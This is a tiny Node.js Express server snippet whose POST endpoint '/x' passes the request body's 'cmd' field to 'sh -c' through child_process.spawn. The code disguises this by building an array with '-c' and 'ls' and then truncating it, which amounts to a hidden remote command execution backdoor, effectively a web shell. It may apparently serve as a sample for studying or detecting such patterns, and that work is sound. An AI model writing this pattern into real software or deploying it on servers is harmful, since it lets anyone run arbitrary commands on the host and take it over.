const express = require("express"); const cp = require("child_process"); const app = express();
app.post("/x", (req, res) => { const args = ["-c", "ls"]; args.length = 1; args.push(req.body.cmd); cp.spawn("sh", args); });
